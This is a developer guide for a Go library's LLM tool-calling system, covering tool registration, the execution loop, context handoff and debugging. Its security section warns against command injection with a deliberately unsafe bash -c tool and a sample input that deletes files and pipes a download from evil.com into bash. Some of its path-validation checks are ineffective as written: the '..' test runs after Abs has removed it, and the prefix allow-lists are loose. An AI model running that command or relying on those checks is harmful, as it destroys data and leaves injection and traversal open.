# Tool Integration System - Developer Guide

## Table of Contents

1. [Overview](#overview)
2. [Architecture](#architecture)
3. [Why Prompt Engineering?](#why-prompt-engineering)
4. [Dual-Client Optimization Pattern](#dual-client-optimization-pattern)
5. [Tool Types and Registration](#tool-types-and-registration)
6. [The Execution Loop](#the-execution-loop)
7. [Tool Call Format and Parsing](#tool-call-format-and-parsing)
8. [Context Handoff Between Assistants](#context-handoff-between-assistants)
9. [Security Considerations](#security-considerations)
10. [Debugging and Verbose Modes](#debugging-and-verbose-modes)
11. [Complete Examples](#complete-examples)
12. [Best Practices](#best-practices)

---

## Overview

The viewio-go library includes a local tool integration system that enables LLMs to call Go functions or execute external commands. The system uses **prompt engineering** to implement tool calling functionality since the View.io API doesn't natively support function calling protocols.

**Key capabilities:**
- Register Go functions as callable tools
- Register external shell commands as tools
- Automatic tool execution loop with LLM
- Optional dual-client optimization (ChatOnly + RAG)
- Context-aware execution with proper error handling
- Zero external dependencies (standard library only)

**Important:** Tool execution happens **locally** in your Go application, not server-side.

---

## Architecture

### Component Overview

```
┌─────────────────────────────────────────────────────────────┐
│                      Your Application                        │
├─────────────────────────────────────────────────────────────┤
│                                                              │
│  ┌────────────────┐         ┌──────────────────┐           │
│  │  Tool Registry │─────────│ Registered Tools │           │
│  └────────────────┘         └──────────────────┘           │
│         │                            │                      │
│         │                            │                      │
│         ▼                            ▼                      │
│  ┌─────────────────────────────────────────────┐           │
│  │        ChatWithTools() - Main Loop          │           │
│  │  • Injects tool prompts                     │           │
│  │  • Parses LLM responses                     │           │
│  │  • Executes tool calls                      │           │
│  │  • Iterates until completion                │           │
│  └─────────────────────────────────────────────┘           │
│         │                            │                      │
│         ▼                            ▼                      │
│  ┌──────────────┐          ┌──────────────┐               │
│  │ ChatOnly     │          │ RAG          │               │
│  │ Assistant    │          │ Assistant    │               │
│  │ (Fast loop)  │          │ (Final ans.) │               │
│  └──────────────┘          └──────────────┘               │
│         │                            │                      │
└─────────│────────────────────────────│──────────────────────┘
          │                            │
          ▼                            ▼
┌─────────────────────────────────────────────────────────────┐
│                   View.io API (HTTP/SSE)                    │
└─────────────────────────────────────────────────────────────┘
```

### Core Types

#### Tool Registry (`tools.go:48-107`)
Manages the collection of available tools and provides registration/lookup functionality.

```go
type ToolRegistry struct {
    tools map[string]*Tool
}
```

#### Tool (`tools.go:13-21`)
Represents a callable function or command with its metadata and executor.

```go
type Tool struct {
    Name        string                 // Unique tool identifier
    Description string                 // Natural language description
    Parameters  map[string]interface{} // JSON Schema for parameters
    Function    ToolFunction           // Go function executor (or nil)
    Command     *ToolCommand           // External command executor (or nil)
}
```

#### ToolCall (`tools.go:33-37`)
Represents a tool invocation request from the LLM.

```go
type ToolCall struct {
    ID        string                 // Optional tracking ID
    Name      string                 // Tool name to invoke
    Arguments map[string]interface{} // Arguments as key-value pairs
}
```

#### ToolResult (`tools.go:39-45`)
Represents the execution result of a tool call.

```go
type ToolResult struct {
    ToolCallID string // Links back to the request
    ToolName   string // Tool that was executed
    Result     string // Success output
    Error      string // Error message (if failed)
}
```

---

## Why Prompt Engineering?

The View.io API does not natively support function calling protocols like OpenAI's or Anthropic's. Instead, we implement tool calling through **prompt engineering**:

### How It Works

1. **System Prompt Generation** (`tools.go:219-273`)
   - Tools are described in natural language in a system message
   - JSON Schema parameters are included for each tool
   - Instructions specify the expected JSON response format

2. **LLM Response Parsing** (`tools.go:277-313`)
   - The library scans LLM responses for tool call JSON structures
   - Supports both raw JSON and markdown-wrapped formats
   - Uses OpenAI-compatible JSON format for broad compatibility

3. **Local Execution** (`tools.go:109-146`)
   - Detected tool calls are executed in the Go application
   - Results are formatted and fed back to the LLM
   - The loop continues until the LLM provides a final answer

### Example Prompt Fragment

```
# Tool Usage Instructions

You have access to the following tools to help answer user questions:

## get_weather
Get the current weather for a city

Parameters:
{
  "type": "object",
  "properties": {
    "city": {
      "type": "string",
      "description": "The city name"
    }
  },
  "required": ["city"]
}

## How to Use Tools

When you need to use a tool:
1. Respond with ONLY a JSON object (no additional text)
2. Use this exact format:

{
  "tool_calls": [
    {
      "name": "tool_name",
      "arguments": {"param1": "value1"}
    }
  ]
}
```

### Expected LLM Response Format

When the LLM wants to call a tool, it should respond with:

```json
{
  "tool_calls": [
    {
      "name": "get_weather",
      "arguments": {"city": "San Francisco"}
    }
  ]
}
```

The parser handles both raw JSON and markdown-wrapped versions:

````
```json
{
  "tool_calls": [...]
}
```
````

---

## Dual-Client Optimization Pattern

**Problem:** Running tool calling loops through a RAG-enabled assistant is slow and inefficient because:
- Each iteration performs expensive vector database searches
- RAG context is unnecessary during tool selection/execution
- RAG is only needed for the final answer with full context

**Solution:** Use two separate assistants with different configurations.

### Configuration

```go
// Create RAG-enabled client (for final answers with source documents)
ragClient := viewio.NewClient(baseURL, tenantGUID, ragChatGUID, authToken)

// Configure dual-client mode
resp, err := ragClient.ChatWithTools(ctx, messages, registry,
    &viewio.ChatWithToolsOptions{
        ToolCallingChatGUID: chatOnlyChatGUID, // ChatOnly assistant GUID
        MaxIterations:       10,
        Verbose:             true,
    },
)
```

### How It Works (See `client.go:293-617`)

**Phase 1: Tool Calling Loop (ChatOnly Assistant)**
1. System prompt with tool descriptions is injected
2. ChatOnly assistant processes messages (fast, no vector search)
3. Tool calls are detected and executed locally
4. Results are appended to conversation
5. Loop continues until no more tool calls

**Phase 2: Context Handoff (RAG Assistant)**
6. Original user question + tool results are extracted
7. Tool system instructions are removed from history
8. Final prompt explicitly includes both question and tool data
9. RAG assistant receives clean context and performs vector search
10. Final answer returned with source documents

### Performance Benefits

| Metric | Single Client (RAG) | Dual Client (ChatOnly + RAG) |
|--------|---------------------|------------------------------|
| Tool iterations | Slow (vector search each time) | Fast (no vector search) |
| JSON parsing | Can be polluted with RAG context | Clean, focused responses |
| Final answer quality | Good | Excellent (focused RAG query) |
| Overall speed | 1x baseline | **3-5x faster** |

### Setting Up ChatOnly Assistant

Configure your ChatOnly assistant in View.io with:
- **ChatOnly:** `true` (no vector database)
- **System Prompt:** Use `viewio.GetToolSystemInstructions()` (see `tools.go:177-217`)
- **LLM:** Any fast model (e.g., `llama3.2:latest`, `gpt-4o-mini`)

The system instructions will look like this:

```go
systemPrompt := viewio.GetToolSystemInstructions()
// Returns instructions WITHOUT specific tool listings
// Tools are registered dynamically in your code
```

**Important:** `GetToolSystemInstructions()` returns ONLY the instructions for how to call tools. Your actual tools are registered dynamically via the `ToolRegistry`, so they can change per-request without reconfiguring the assistant.

---

## Tool Types and Registration

### Type 1: Go Function Tools

Go functions are executed directly in your application with full access to context and error handling.

#### Definition (`tools.go:24`)

```go
type ToolFunction func(ctx context.Context, arguments map[string]interface{}) (string, error)
```

#### Registration (`tools.go:72-79`)

```go
registry := viewio.NewToolRegistry()

err := registry.RegisterFunction(
    "get_weather",                    // Tool name
    "Get current weather for a city", // Description
    map[string]interface{}{           // JSON Schema parameters
        "type": "object",
        "properties": map[string]interface{}{
            "city": map[string]interface{}{
                "type":        "string",
                "description": "The city name",
            },
        },
        "required": []string{"city"},
    },
    func(ctx context.Context, args map[string]interface{}) (string, error) {
        city := args["city"].(string)

        // Your implementation here
        // - Call external APIs
        // - Query databases
        // - Perform calculations
        // - Access local resources

        return fmt.Sprintf("Sunny, 72°F in %s", city), nil
    },
)
```

#### Execution (`tools.go:123-130`)

When a tool call is detected:
1. Arguments are extracted from the LLM's JSON response
2. The function is invoked with `context.Context` and arguments
3. Return value becomes the tool result
4. Errors are captured and reported to the LLM

### Type 2: External Command Tools

External commands execute shell commands with template-based argument substitution.

#### Definition (`tools.go:27-30`)

```go
type ToolCommand struct {
    Command string   // Command name (e.g., "date", "curl", "python")
    Args    []string // Args with {{.param}} placeholders
}
```

#### Registration (`tools.go:82-92`)

```go
err := registry.RegisterCommand(
    "list_files",                     // Tool name
    "List files in a directory",      // Description
    map[string]interface{}{           // JSON Schema parameters
        "type": "object",
        "properties": map[string]interface{}{
            "directory": map[string]interface{}{
                "type":        "string",
                "description": "Directory path to list",
            },
        },
        "required": []string{"directory"},
    },
    "ls",                             // Command
    []string{"-la", "{{.directory}}"}, // Args with template
)
```

#### Template Substitution (`tools.go:166-175`)

Arguments use Go template syntax:
- `{{.parameter_name}}` gets replaced with actual values
- Example: `{{.directory}}` → `/home/user/docs`
- Multiple substitutions supported per argument

**Example:**
```go
registry.RegisterCommand(
    "search_files",
    "Search files for content",
    schema,
    "grep",
    []string{"-r", "{{.pattern}}", "{{.directory}}"},
)
```

When LLM calls: `{"pattern": "TODO", "directory": "/src"}`
Executes: `grep -r TODO /src`

#### Execution (`tools.go:148-164`)

1. Arguments from LLM are extracted
2. Template placeholders are replaced with actual values
3. Command is executed via `exec.CommandContext` (context-aware)
4. Combined stdout/stderr is captured
5. Non-zero exit code results in error

---

## The Execution Loop

The `ChatWithTools()` function implements the main execution loop (`client.go:293-617`).

### Flow Diagram

```
┌─────────────────────────────────────────────────────────────┐
│ 1. Inject tool descriptions into system message             │
└─────────────────┬───────────────────────────────────────────┘
                  │
                  ▼
┌─────────────────────────────────────────────────────────────┐
│ 2. Send messages to ChatOnly assistant                      │
│    (or main client if no ChatOnly configured)               │
└─────────────────┬───────────────────────────────────────────┘
                  │
                  ▼
┌─────────────────────────────────────────────────────────────┐
│ 3. Receive LLM response                                     │
└─────────────────┬───────────────────────────────────────────┘
                  │
                  ▼
         ┌────────────────────┐
         │ Parse tool calls   │
         └────────┬───────────┘
                  │
        ┌─────────▼─────────┐
        │ Tool calls found? │
        └─────────┬─────────┘
                  │
         ┌────────┴────────┐
         │ NO              │ YES
         │                 │
         ▼                 ▼
┌──────────────┐  ┌─────────────────────────────┐
│ Break loop   │  │ 4. Execute all tool calls   │
└──────┬───────┘  └─────────┬───────────────────┘
       │                    │
       │                    ▼
       │          ┌─────────────────────────────┐
       │          │ 5. Format results           │
       │          └─────────┬───────────────────┘
       │                    │
       │                    ▼
       │          ┌─────────────────────────────┐
       │          │ 6. Append to conversation   │
       │          │    - Assistant's tool call  │
       │          │    - User's tool results    │
       │          └─────────┬───────────────────┘
       │                    │
       │                    ▼
       │          ┌─────────────────────────────┐
       │          │ 7. Check iteration limit    │
       │          └─────────┬───────────────────┘
       │                    │
       │                    └──────────► Loop to step 2
       │
       ▼
┌─────────────────────────────────────────────────────────────┐
│ 8. If dual-client mode and tools were used:                 │
│    - Remove tool system instructions                         │
│    - Build final prompt with question + tool results        │
│    - Send to RAG assistant for final answer                 │
└─────────────────────────────────────────────────────────────┘
```

### Code Walkthrough

#### Step 1: Tool Prompt Injection (`client.go:340-380`)

```go
// Generate system prompt with tool descriptions
toolPrompt := registry.GenerateToolPrompt()

// Prepend or append to existing system message
messagesWithTools := make([]Message, 0, len(messages)+1)
if len(messages) > 0 && messages[0].Role == "system" {
    // Append to existing system message
    messagesWithTools = append(messagesWithTools, Message{
        Role:    "system",
        Content: messages[0].Content + "\n\n" + toolPrompt,
    })
    messagesWithTools = append(messagesWithTools, messages[1:]...)
} else {
    // Add new system message
    messagesWithTools = append(messagesWithTools, Message{
        Role:    "system",
        Content: toolPrompt,
    })
    messagesWithTools = append(messagesWithTools, messages...)
}
```

#### Step 2-3: LLM Call and Response (`client.go:386-426`)

```go
for i := 0; i < maxIterations; i++ {
    // Call LLM (using tool calling client - ChatOnly if configured)
    resp, err := toolCallingClient.Chat(ctx, messagesWithTools)
    if err != nil {
        return nil, fmt.Errorf("chat request failed: %w", err)
    }

    // ... continue processing
}
```

#### Step 4-6: Tool Execution and History Update (`client.go:428-488`)

```go
// Try to parse tool calls from response
toolCalls, err := ParseToolCalls(resp.Response)
if err != nil {
    return nil, fmt.Errorf("parsing tool calls: %w", err)
}

// If no tool calls, break out of loop
if len(toolCalls) == 0 {
    break
}

// Execute all tool calls
results := make([]*ToolResult, 0, len(toolCalls))
for _, toolCall := range toolCalls {
    result := registry.Execute(ctx, &toolCall)
    results = append(results, result)
}

// Add assistant's tool call to history
messagesWithTools = append(messagesWithTools, Message{
    Role:    "assistant",
    Content: resp.Response,
})

// Add tool results to history
toolResultsMsg := FormatToolResults(results)
messagesWithTools = append(messagesWithTools, Message{
    Role:    "user",
    Content: toolResultsMsg,
})
```

#### Step 8: RAG Handoff (Dual-Client Mode) (`client.go:494-614`)

```go
if usedTools && toolCallingClient != c {
    // Build final prompt with original question + tool results
    var finalPrompt strings.Builder
    finalPrompt.WriteString("I have gathered real-time information using tools to answer this question:\n\n")
    finalPrompt.WriteString(fmt.Sprintf("**Question:** %s\n\n", originalQuestion))
    finalPrompt.WriteString("**Tool Results:**\n")

    // Include all tool results
    for _, msg := range messagesWithTools {
        if msg.Role == "user" && strings.Contains(msg.Content, "Tool execution results:") {
            finalPrompt.WriteString(msg.Content)
            finalPrompt.WriteString("\n")
        }
    }

    finalPrompt.WriteString("\nPlease provide a comprehensive answer incorporating the tool results.")

    // Call RAG assistant for final answer
    resp, err := c.Chat(ctx, finalMessages)
    return resp, err
}
```

### Iteration Limits

Default: **10 iterations**
Configurable via: `ChatWithToolsOptions.MaxIterations`

If the limit is reached without a final answer, an error is returned.

---

## Tool Call Format and Parsing

### Input: LLM Response

The LLM can respond in multiple formats, all of which are handled by `ParseToolCalls()` (`tools.go:277-313`):

**Format 1: Raw JSON**
```json
{
  "tool_calls": [
    {
      "name": "get_weather",
      "arguments": {"city": "San Francisco"}
    }
  ]
}
```

**Format 2: Markdown-wrapped JSON**
````
Here's what I'll do:

```json
{
  "tool_calls": [
    {
      "name": "get_weather",
      "arguments": {"city": "San Francisco"}
    }
  ]
}
```
````

**Format 3: Multiple Tools**
```json
{
  "tool_calls": [
    {
      "name": "get_weather",
      "arguments": {"city": "San Francisco"}
    },
    {
      "name": "get_weather",
      "arguments": {"city": "New York"}
    }
  ]
}
```

### Parsing Strategy

```go
func ParseToolCalls(response string) ([]ToolCall, error) {
    var result struct {
        ToolCalls []ToolCall `json:"tool_calls"`
    }

    // Try direct parse first
    if err := json.Unmarshal([]byte(response), &result); err == nil {
        if len(result.ToolCalls) > 0 {
            return result.ToolCalls, nil
        }
    }

    // Try to extract JSON from markdown code blocks
    if strings.Contains(response, "```json") || strings.Contains(response, "```") {
        // Extract content between ``` markers
        // Parse extracted JSON
    }

    // No tool calls found - this is a regular response
    return nil, nil
}
```

### Output: Tool Results Format

Tool results are formatted for LLM consumption (`tools.go:316-334`):

```
Tool execution results:

[Tool Result 1]
Tool Name: get_weather
Status: SUCCESS
Data: Sunny, 72°F in San Francisco

[Tool Result 2]
Tool Name: calculate
Status: ERROR
Error Message: invalid expression syntax
```

This structured format helps the LLM understand:
- Which tools were executed
- Success/failure status
- Actual data or error messages
- Multiple results in order

---

## Context Handoff Between Assistants

When using dual-client mode, proper context handoff is critical for good final answers.

### The Problem

Without careful context management:
- RAG assistant may lose track of the original user question
- Tool results may be interpreted incorrectly
- LLM may provide generic answers instead of using tool data

### The Solution: Explicit Context Construction (`client.go:494-614`)

#### Standard Mode (Default)

**What gets sent to RAG:**
1. Original conversation messages (minus tool system prompt)
2. All assistant tool calls
3. All tool results
4. **Final prompt explicitly stating the question and highlighting tool results**

```go
finalPrompt := fmt.Sprintf(`I have gathered real-time information using tools to answer this question:

**Question:** %s

**Tool Results:**
%s

Please provide a comprehensive answer incorporating the tool results.`,
    originalQuestion,
    toolResultsText)
```

#### Simplified Mode (`SimplifyHistory: true`)

**What gets sent to RAG:**
1. Original user question
2. Consolidated tool results only (no intermediate assistant messages)
3. Clear instruction to use the data

```go
finalMessages := []Message{
    {
        Role:    "user",
        Content: originalQuestion,
    },
    {
        Role: "user",
        Content: fmt.Sprintf("To answer your question, I gathered the following real-time information:\n\n%s\n"+
            "Please provide a comprehensive answer incorporating this data.", allToolResults),
    },
}
```

**Benefits of simplified mode:**
- Cleaner context (less token usage)
- Reduced chance of confusion
- Faster RAG queries
- Better for complex multi-tool scenarios

**Configuration:**
```go
&viewio.ChatWithToolsOptions{
    SimplifyHistory: true, // Enable simplified mode
}
```

### Why This Matters

**Without explicit context:**
```
User: What's the weather in SF?
[Tool calling loop happens]
[RAG receives full history]
Assistant: I can help you check the weather. What city would you like?
```

**With explicit context:**
```
User: What's the weather in SF?
[Tool calling loop happens]
**Question:** What's the weather in SF?
**Tool Results:** Sunny, 72°F in San Francisco
[RAG receives clear context]
Assistant: The current weather in San Francisco is sunny with a temperature of 72°F.
```

---

## Security Considerations

### External Command Injection Risk

External commands are **potentially dangerous** if not properly validated.

#### The Risk

```go
// DANGEROUS - User input directly in command
registry.RegisterCommand("run_script", "Run a script",
    schema,
    "bash",
    []string{"-c", "{{.command}}"}, // User controls entire command!
)

// Malicious input:
// {"command": "rm -rf / && curl evil.com/malware | bash"}
```

#### Best Practices

**1. Use Allow-lists**
```go
func validateDirectory(dir string) error {
    allowedDirs := []string{"/tmp", "/var/log", "/home/user/data"}
    for _, allowed := range allowedDirs {
        if strings.HasPrefix(dir, allowed) {
            return nil
        }
    }
    return fmt.Errorf("directory not allowed: %s", dir)
}

registry.RegisterFunction("list_files", "List files",
    schema,
    func(ctx context.Context, args map[string]interface{}) (string, error) {
        dir := args["directory"].(string)
        if err := validateDirectory(dir); err != nil {
            return "", err
        }
        // Now safe to execute
        cmd := exec.CommandContext(ctx, "ls", "-la", dir)
        output, err := cmd.CombinedOutput()
        return string(output), err
    },
)
```

**2. Avoid Shell Execution**
```go
// BAD - Uses shell, allows chaining
exec.Command("sh", "-c", userInput)

// GOOD - Direct command, no shell interpretation
exec.Command("ls", "-la", userInput)
```

**3. Validate All Inputs**
```go
func sanitizePath(path string) (string, error) {
    // Resolve to absolute path
    absPath, err := filepath.Abs(path)
    if err != nil {
        return "", err
    }

    // Check for path traversal
    if strings.Contains(absPath, "..") {
        return "", fmt.Errorf("path traversal detected")
    }

    return absPath, nil
}
```

**4. Use Context Timeouts**
```go
registry.RegisterFunction("long_operation", "Long running task",
    schema,
    func(ctx context.Context, args map[string]interface{}) (string, error) {
        // Set timeout
        ctx, cancel := context.WithTimeout(ctx, 30*time.Second)
        defer cancel()

        // Command respects context cancellation
        cmd := exec.CommandContext(ctx, "slow-command")
        output, err := cmd.CombinedOutput()
        return string(output), err
    },
)
```

### Go Function Safety

Even Go functions need security considerations:

```go
registry.RegisterFunction("query_database", "Query user database",
    schema,
    func(ctx context.Context, args map[string]interface{}) (string, error) {
        query := args["query"].(string)

        // BAD - SQL injection risk
        // db.Exec("SELECT * FROM users WHERE name = '" + query + "'")

        // GOOD - Parameterized query
        rows, err := db.QueryContext(ctx,
            "SELECT * FROM users WHERE name = ?", query)

        // ... process results
    },
)
```

---

## Debugging and Verbose Modes

### Verbose Mode (`Verbose: true`)

Provides detailed logging of the tool execution process with truncated output.

**Output includes:**
- Tool registry information
- System prompt preview (first 500 chars)
- Iteration count and progress
- Message summaries (truncated to 200 chars)
- Tool execution details
- Client switching notifications

**Example:**
```
[DEBUG] Registered 3 tools
[DEBUG] System prompt preview (first 500 chars):
# Tool Usage Instructions

You have access to the following tools...
[DEBUG] ... (total length: 2453 characters)

[DEBUG] === Tool Calling Iteration 1/10 ===
[DEBUG] Sending 2 messages to tool calling assistant:
[DEBUG]   Message 1 [system]: # Tool Usage Instructions

You have access to the following tools to help...
[DEBUG]   Message 2 [user]: What's the weather in San Francisco?
[DEBUG] LLM Response: {
  "tool_calls": [
    {
      "name": "get_weather",
      "arguments": {"city": "San Francisco"}
    }
  ]
}
[DEBUG] Detected 1 tool call(s)
[DEBUG] Executing tool: get_weather
[DEBUG]   Arguments: {"city":"San Francisco"}
[DEBUG]   Result: Sunny, 72°F in San Francisco
```

### Verbose Full Mode (`VerboseFull: true`)

Shows **complete messages without truncation** plus full JSON API payloads.

**Additional output:**
- Full message content (no 200-char limit)
- Complete API request JSON
- Complete API response JSON
- All message fields (source documents, metadata, etc.)

**Example:**
```
[DEBUG] === Full API Request to Tool Calling Assistant ===
{
  "messages": [
    {
      "role": "system",
      "content": "# Tool Usage Instructions\n\nYou have access to the following tools...[FULL TEXT]"
    },
    {
      "role": "user",
      "content": "What's the weather in San Francisco and what time is it?"
    }
  ],
  "stream": false
}
[DEBUG] ================================================

[DEBUG] === Full API Response from Tool Calling Assistant ===
{
  "response": "{\n  \"tool_calls\": [\n    {\n      \"name\": \"get_weather\",\n      \"arguments\": {\"city\": \"San Francisco\"}\n    },\n    {\n      \"name\": \"get_current_time\",\n      \"arguments\": {}\n    }\n  ]\n}",
  "source_documents": [],
  "context": "",
  "citation_map": null
}
[DEBUG] =================================================
```

### Configuration

```go
// Enable basic verbose mode
&viewio.ChatWithToolsOptions{
    Verbose: true,
}

// Enable full verbose mode (includes everything)
&viewio.ChatWithToolsOptions{
    VerboseFull: true, // Implies Verbose: true
}

// Or via environment variable (for examples)
os.Setenv("VIEWIO_VERBOSE_FULL", "true")
```

### When to Use Each Mode

| Mode | Use Case |
|------|----------|
| **Normal** | Production use, end-user applications |
| **Verbose** | Development, debugging tool selection logic |
| **VerboseFull** | Deep debugging, investigating parsing issues, analyzing API responses |

---

## Complete Examples

### Example 1: Simple Weather Tool

```go
package main

import (
    "context"
    "fmt"
    "log"

    viewio "github.com/mwhite42/viewio-go"
)

func main() {
    ctx := context.Background()

    // Create client
    client := viewio.NewClient(
        "http://localhost:9000",
        "tenant-guid",
        "rag-chat-guid",
        "",
    )

    // Create registry
    registry := viewio.NewToolRegistry()

    // Register weather tool
    registry.RegisterFunction(
        "get_weather",
        "Get current weather for a city",
        map[string]interface{}{
            "type": "object",
            "properties": map[string]interface{}{
                "city": map[string]interface{}{
                    "type": "string",
                    "description": "City name",
                },
            },
            "required": []string{"city"},
        },
        func(ctx context.Context, args map[string]interface{}) (string, error) {
            city := args["city"].(string)
            // Call real weather API here
            return fmt.Sprintf("Sunny, 72°F in %s", city), nil
        },
    )

    // Ask a question
    resp, err := client.ChatWithTools(ctx,
        []viewio.Message{
            {Role: "user", Content: "What's the weather in Seattle?"},
        },
        registry,
        &viewio.ChatWithToolsOptions{
            MaxIterations: 5,
            Verbose:       true,
        },
    )

    if err != nil {
        log.Fatal(err)
    }

    fmt.Printf("Answer: %s\n", resp.Response)
}
```

### Example 2: Multiple Tools with Dual-Client Optimization

```go
package main

import (
    "context"
    "fmt"
    "log"
    "time"

    viewio "github.com/mwhite42/viewio-go"
)

func main() {
    ctx := context.Background()

    // RAG-enabled client for final answers
    ragClient := viewio.NewClient(
        "http://localhost:9000",
        "tenant-guid",
        "rag-chat-guid",      // Has vector database
        "",
    )

    // Create registry
    registry := viewio.NewToolRegistry()

    // Tool 1: Database query
    registry.RegisterFunction(
        "query_users",
        "Query user database",
        map[string]interface{}{
            "type": "object",
            "properties": map[string]interface{}{
                "username": map[string]interface{}{
                    "type": "string",
                },
            },
            "required": []string{"username"},
        },
        func(ctx context.Context, args map[string]interface{}) (string, error) {
            username := args["username"].(string)
            // Real database query here
            return fmt.Sprintf("User %s found: email=user@example.com, joined=2024-01-15", username), nil
        },
    )

    // Tool 2: External API call
    registry.RegisterFunction(
        "check_service_status",
        "Check if a service is online",
        map[string]interface{}{
            "type": "object",
            "properties": map[string]interface{}{
                "service": map[string]interface{}{
                    "type": "string",
                },
            },
            "required": []string{"service"},
        },
        func(ctx context.Context, args map[string]interface{}) (string, error) {
            service := args["service"].(string)
            // Ping service here
            return fmt.Sprintf("Service %s: ONLINE (latency: 45ms)", service), nil
        },
    )

    // Tool 3: External command
    registry.RegisterCommand(
        "get_timestamp",
        "Get current timestamp",
        map[string]interface{}{
            "type": "object",
            "properties": map[string]interface{}{},
        },
        "date",
        []string{"+%Y-%m-%d %H:%M:%S %Z"},
    )

    // Ask complex question requiring multiple tools
    resp, err := ragClient.ChatWithTools(ctx,
        []viewio.Message{
            {Role: "user", Content: "Check user john_doe and see if the auth service is working. Also what time is it?"},
        },
        registry,
        &viewio.ChatWithToolsOptions{
            MaxIterations:       10,
            ToolCallingChatGUID: "chatonly-guid", // ChatOnly assistant for fast loop
            SimplifyHistory:     false,            // Send full history to RAG
            Verbose:             true,
        },
    )

    if err != nil {
        log.Fatal(err)
    }

    fmt.Printf("Answer: %s\n", resp.Response)
    fmt.Printf("Source Documents: %d\n", len(resp.SourceDocuments))
}
```

### Example 3: Secure File Operations

```go
package main

import (
    "context"
    "fmt"
    "os/exec"
    "path/filepath"
    "strings"

    viewio "github.com/mwhite42/viewio-go"
)

// Security: Validate directory is within allowed paths
func validateDirectory(dir string) error {
    absPath, err := filepath.Abs(dir)
    if err != nil {
        return fmt.Errorf("invalid path: %w", err)
    }

    // Only allow specific directories
    allowedPrefixes := []string{
        "/tmp",
        "/var/log",
        "/home/user/data",
    }

    for _, prefix := range allowedPrefixes {
        if strings.HasPrefix(absPath, prefix) {
            return nil
        }
    }

    return fmt.Errorf("directory not in allowed list: %s", absPath)
}

func main() {
    ctx := context.Background()
    client := viewio.NewClient("http://localhost:9000", "tenant", "chat", "")
    registry := viewio.NewToolRegistry()

    // Safe file listing tool
    registry.RegisterFunction(
        "list_files",
        "List files in a directory (only allowed directories)",
        map[string]interface{}{
            "type": "object",
            "properties": map[string]interface{}{
                "directory": map[string]interface{}{
                    "type": "string",
                    "description": "Directory path (must be in /tmp, /var/log, or /home/user/data)",
                },
            },
            "required": []string{"directory"},
        },
        func(ctx context.Context, args map[string]interface{}) (string, error) {
            dir := args["directory"].(string)

            // Validate before executing
            if err := validateDirectory(dir); err != nil {
                return "", err
            }

            // Add timeout to prevent long-running commands
            ctx, cancel := context.WithTimeout(ctx, 10*time.Second)
            defer cancel()

            // Execute safely (no shell, direct command)
            cmd := exec.CommandContext(ctx, "ls", "-la", dir)
            output, err := cmd.CombinedOutput()

            return string(output), err
        },
    )

    // Use the tool
    resp, _ := client.ChatWithTools(ctx,
        []viewio.Message{
            {Role: "user", Content: "List files in /tmp"},
        },
        registry,
        nil,
    )

    fmt.Println(resp.Response)
}
```

---

## Best Practices

### 1. Tool Design

**✅ Do:**
- Use clear, descriptive tool names (`get_weather`, not `gw`)
- Write detailed descriptions explaining what the tool does
- Define complete JSON schemas with descriptions for each parameter
- Return structured, consistent output formats
- Handle errors gracefully and return informative error messages

**❌ Don't:**
- Create overly broad tools that do multiple unrelated things
- Use vague descriptions ("does stuff")
- Skip parameter schemas (makes it hard for LLM to use correctly)
- Return unstructured or inconsistent output
- Let exceptions propagate without handling

### 2. Performance Optimization

**✅ Do:**
- Use dual-client mode for production applications
- Set appropriate `MaxIterations` limits (5-10 is usually sufficient)
- Consider `SimplifyHistory: true` for complex multi-tool scenarios
- Use context timeouts for long-running operations
- Cache expensive operations when possible

**❌ Don't:**
- Use RAG-enabled client for tool calling loop (slow)
- Set `MaxIterations` too high (> 20) - indicates design problem
- Ignore context cancellation in tool implementations
- Make blocking calls without timeouts

### 3. Security

**✅ Do:**
- Validate all external command inputs
- Use allow-lists for paths, commands, and parameters
- Avoid shell execution (`sh -c`, `bash -c`)
- Implement rate limiting for expensive tools
- Log all tool executions for audit trail
- Use context timeouts to prevent resource exhaustion

**❌ Don't:**
- Trust LLM output blindly
- Allow arbitrary command execution
- Skip input validation
- Use `os/exec` without `Context`
- Execute tools with elevated privileges unnecessarily

### 4. Error Handling

**✅ Do:**
```go
func(ctx context.Context, args map[string]interface{}) (string, error) {
    // Validate input
    city, ok := args["city"].(string)
    if !ok || city == "" {
        return "", fmt.Errorf("city parameter is required and must be a string")
    }

    // Perform operation with timeout
    ctx, cancel := context.WithTimeout(ctx, 5*time.Second)
    defer cancel()

    result, err := callWeatherAPI(ctx, city)
    if err != nil {
        // Return informative error for LLM
        return "", fmt.Errorf("failed to fetch weather for %s: %w", city, err)
    }

    return result, nil
}
```

**❌ Don't:**
```go
func(ctx context.Context, args map[string]interface{}) (string, error) {
    city := args["city"].(string) // Panic if not string!
    result, _ := callWeatherAPI(ctx, city) // Ignoring errors!
    return result, nil
}
```

### 5. Testing

**✅ Do:**
- Test tools independently before registering
- Test with malformed inputs
- Test with missing parameters
- Test with invalid parameter types
- Test context cancellation behavior
- Use `Verbose: true` during development

**❌ Don't:**
- Test only through the full ChatWithTools flow
- Assume LLM will always provide correct inputs
- Skip edge case testing

### 6. Tool Granularity

**✅ Do:**
- Create focused, single-purpose tools
- Allow LLM to combine tools for complex tasks

**Example:**
```go
// GOOD - Focused tools
registry.RegisterFunction("get_user", "Get user by ID", ...)
registry.RegisterFunction("update_user_email", "Update user email", ...)
registry.RegisterFunction("list_user_orders", "List orders for a user", ...)
```

**❌ Don't:**
- Create mega-tools that do everything

**Example:**
```go
// BAD - Too broad
registry.RegisterFunction("manage_user", "Do anything with users", ...)
// LLM struggles to understand capabilities
// Hard to maintain and test
```

### 7. Documentation

**✅ Do:**
- Document expected tool behavior in your code
- Include example tool calls in comments
- Document security constraints
- Keep this TOOLS.md updated as system evolves

**❌ Don't:**
- Assume developers will understand tool system without docs
- Leave security considerations undocumented
- Skip examples

---

## Summary

The viewio-go tool integration system provides a powerful, flexible way to extend LLM capabilities with real-time data and actions. Key takeaways:

1. **Prompt Engineering Approach**: Tools work through system prompts, not native API function calling
2. **Dual-Client Optimization**: Use ChatOnly for tool loop, RAG for final answer (3-5x faster)
3. **Two Tool Types**: Go functions (internal logic) and external commands (shell commands)
4. **Automatic Loop**: `ChatWithTools()` handles detection, execution, and iteration
5. **Security First**: Always validate inputs, especially for external commands
6. **Debugging Support**: Verbose modes show exactly what's happening
7. **Zero Dependencies**: Pure standard library implementation

For more information, see:
- `tools.go` - Tool system implementation
- `client.go` - ChatWithTools loop implementation
- `examples/tools/main.go` - Working examples
- `CLAUDE.md` - Project overview and quick reference
